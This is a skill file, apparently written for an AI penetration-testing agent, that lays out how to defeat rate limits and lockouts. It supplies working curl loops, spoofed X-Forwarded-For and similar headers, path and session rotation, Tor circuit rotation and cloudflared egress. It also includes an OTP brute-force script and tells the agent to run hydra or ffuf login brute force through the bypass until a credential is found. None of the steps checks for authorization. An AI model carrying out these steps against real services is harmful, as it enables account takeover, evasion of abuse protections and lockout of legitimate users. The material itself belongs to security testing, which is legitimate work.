---
name: ratelimit-bypass
description: "Invoke skill when a rate limit, lockout, or request quota blocks the engagement: measure the limit and its window, then defeat it with header and IP spoofing, path and case variation, parameter padding, session and cookie rotation, proxy and Tor rotation, and Cloudflare tunnel egress — and prove the limit is actually gone."
---

# Rate-limit bypass

A rate limit is a finding when it lets an attacker do something the limit was meant to prevent: brute force a login, enumerate a user list, or burn a quota. Prove the limit is gone by exceeding it.

## Boundaries

- Measure the limit before defeating it. An unmeasured bypass is a guess.
- Rotating IPs is cheap but noisy; keep the request rate per identity sane so the target stays up.
- Lockout bypass on a real account can lock the real user out. Note the account and the lockout window.
- Record the identity used for every request (IP, header, cookie, session) or the result is unreproducible.

## Phase 1: measure the limit

```bash
# find the threshold and the window with a cheap endpoint
for i in $(seq 1 40); do
  curl -s -o /dev/null -w "%{http_code} %{time_total}\n" https://target.tld/api/ping
done
```

Read the response headers: `X-RateLimit-Limit`, `X-RateLimit-Remaining`, `X-RateLimit-Reset`, `Retry-After`, `RateLimit-*` (draft), `X-Rate-Limit-*`. Note the status that signals the block (429, 403, 503, or a 200 with an error body) and the exact window (per second, minute, hour, day).

Classify the key: is the limit per IP, per session, per account, per API key, or per route? The key decides the bypass.

## Probe & adaptive client scripts

```bash
python3 skills/ratelimit-bypass/scripts/ratelimit_probe.py --url https://target/api/ping --n 40 --delay 0.25
python3 skills/ratelimit-bypass/scripts/http_client.py --url https://target/api/x --impersonate chrome --cookie-jar /workspace/cookies.json --save-cookies
```
`ratelimit_probe.py` measures the threshold/window and prints a JSON summary (first block, RateLimit headers, recommended delay/rps). `http_client.py` is the adaptive client (Retry-After/backoff + cookie jar + optional XFF rotation) — use it for the actual probes.

## Phase 2: identity spoofing

If the key is the client IP and the app trusts a header, the limit is free to reset.

- `X-Forwarded-For: 1.2.3.4` — increment per request
- `X-Real-IP`, `X-Client-IP`, `X-Originating-IP`, `X-Remote-IP`, `X-Remote-Addr`, `CF-Connecting-IP`, `True-Client-IP`, `Forwarded: for=1.2.3.4`
- Chain them: `X-Forwarded-For: 1.1.1.1, 2.2.2.2` — some stacks take the first, some the last, some the whole string as the key
- IPv6 forms of the same address (`::1`, `0:0:0:0:0:0:0:1`, `::ffff:127.0.0.1`) where the key is a parsed address

Confirm the header is honoured: send 40 requests with a fresh `X-Forwarded-For` each and watch the counter stop moving.

## Phase 3: key variation without a new IP

When the key is the route, the session, or the account, change the key.

- **Path variation**: `/api/login`, `/api/login/`, `/api//login`, `/api/./login`, `/api/x/../login`, `/API/login`, `/api/login%00`, `/api/login?` — each may hash to a different bucket.
- **Query padding**: append a unique throwaway parameter (`?x=1`, `?x=2`) so the cache and limiter key differ.
- **Case and encoding**: `/Api/Login`, `/api/%6cogin`.
- **Session rotation**: drop the cookie each request, or rotate a fresh session per attempt.
- **Account rotation**: spread the attack across a user list instead of hammering one account.
- **API key rotation**: if several keys are in scope, round-robin them.

## Phase 4: egress rotation

When the key is genuinely the source IP and no header is trusted.

```bash
# proxychains4 is in the worker image and already points at the task's
# egress gateway (PROXYCHAINS_CONF_FILE is set, config written at start).
# Every request through it leaves from the rotating upstream pool.
proxychains4 curl -s https://target.tld/api/ping

# Tor: new circuit per request
tor & sleep 5
for i in $(seq 1 20); do
  kill -HUP $(pgrep -x tor); sleep 2
  curl -s --socks5-hostname 127.0.0.1:9050 -o /dev/null -w "%{http_code}\n" https://target.tld/api/ping
done

# Cloudflare tunnel: egress from Cloudflare's edge, not the worker IP
cloudflared tunnel --url http://localhost:8080
```

Tor exit nodes are widely blocked; use them for the login brute force, not for the whole engagement. A tunnel is the fallback when the worker's own IP is banned outright.

## Phase 4b: no limit at all — the absence is the finding

A bypass needs a limit to defeat. An auth verifier with **no** limit needs no bypass, and the absence is its own finding — but only when the verifier guards something guessable. Measure it before you call it.

The verifier must be one of: OTP/PIN, password, reset token, coupon/voucher code, invite code, or a short numeric ID that grants access. A missing limit on `/api/ping` is not a finding.

```bash
# one token, N wrong guesses, watch for 429 / lockout / captcha / delay
TOK=$(curl -s -X POST https://target.tld/api/otp/send -d '{"phone":"08xx"}' | jq -r .token)
for i in $(seq -w 1 40); do
  curl -s -o /dev/null -w "%{http_code} %{time_total}\n" \
    -X POST https://target.tld/api/otp/verify \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"$TOK\",\"otp\":\"$i\"}"
done | tee otp_series.txt
```

Read the series, not the last line:

| Series | Verdict |
|---|---|
| 40× `401`, flat `time_total`, no 429 | no throttle — measure the search space and report |
| 40× `401`, `time_total` climbing | delay-based throttle — measure the slope, it may still be brute-forceable |
| 429 appears at request N | limit exists at N — that is Phase 1, go bypass it |
| 200 on a wrong code | the verifier is broken outright — that is auth bypass, escalate immediately |
| lockout after N, but a *new* token resets it | per-token limit, not per-account — rotate tokens, that is the bypass |

Then state the cost as a number, because "no rate limit" alone is not impact:

```
space = 10^6 (6-digit OTP)
observed rate = 1.8 req/s (single connection, no parallelism)
time to exhaust = 10^6 / 1.8 / 3600 ≈ 154 hours single-threaded
with 50 parallel connections ≈ 3.1 hours
token TTL = 300s  →  TTL expires before exhaustion  →  NOT exploitable as-is
```

That last line is the whole point. A missing throttle with a 5-minute token TTL and a 6-digit space is a hardening note, not a finding. A missing throttle with a 4-digit space, or a token that does not expire, or a verifier that accepts the same token after a successful guess, is a finding. Compute the arithmetic before you write it up.

Also test the second token: a limit that exists on token A but not token B means the limit is per-token, and the bypass is minting tokens.

## Phase 5: prove it and hand off

Run the real attack through the working bypass: `hydra`/`ffuf` for the login, `ffuf`/`gobuster` for enumeration, `nomore403` for the 403 path set. Show the request count that exceeds the measured limit with no block, and the concrete outcome (valid credential found, user list enumerated, quota exhausted).

## Tools

| Tool | Use | Notes |
|---|---|---|
| curl | measure the limit, one hypothesis per request | always available |
| ffuf | replay the attack with `-rate` and rotating headers | `-H "X-Forwarded-For: FUZZ"` |
| hydra | login brute force through the bypass | `-t` threads, `-w` wait |
| proxychains4 | proxy rotation | in the worker image, pre-pointed at the egress gateway |
| tor | circuit rotation | apt package, SOCKS on 9050 |
| cloudflared | egress from Cloudflare's edge | `tunnel --url` |
| nomore403 | 403/401 path and header set | `-u URL` |
| byp4xx | path and header mutation | `--rate N` |
| wafw00f | identify the device that owns the limiter | run first |

## Completion self-check

- [ ] limit measured: threshold, window, and the block status recorded.
- [ ] the limiting key classified (IP, session, account, key, route).
- [ ] the bypass that works named and replayed.
- [ ] the real attack run through the bypass, outcome shown.
- [ ] request count exceeding the limit with no block in the evidence.
- [ ] if no limit exists: the verifier named, the search space and TTL multiplied out, and the verdict (finding vs hardening note) stated with the arithmetic.

---
## Worker checklist (every run)

- Restate the intent in one line and do only that; no opportunistic detours.
- Measure the limit first; write the raw status/header series into the task directory.
- One hypothesis per request; log the identity used (IP, header, cookie, session) with each.
- Record each candidate as a fact with its evidence: identity, request count, status series.
- Stop on the first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off with one copy-pastable command.
- Respect pacing: keep the per-identity rate sane even while rotating identities.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a bypass you did not observe; quote the raw status series.

## Penetration testing checklist

- [ ] threshold and window measured, block status identified.
- [ ] rate-limit response headers read and recorded.
- [ ] limiting key classified before any bypass attempt.
- [ ] `X-Forwarded-For` and the other IP headers tested, honoured header confirmed.
- [ ] path, case, encoding, and query-padding variation tested.
- [ ] session, account, and API-key rotation tested where the key allows.
- [ ] proxy, Tor, and tunnel egress tested when the key is the source IP.
- [ ] real attack run through the bypass, outcome shown.
- [ ] lockout window and any real-account impact noted.
- [ ] negative results recorded: "limit key is X, header ignored" is coverage.
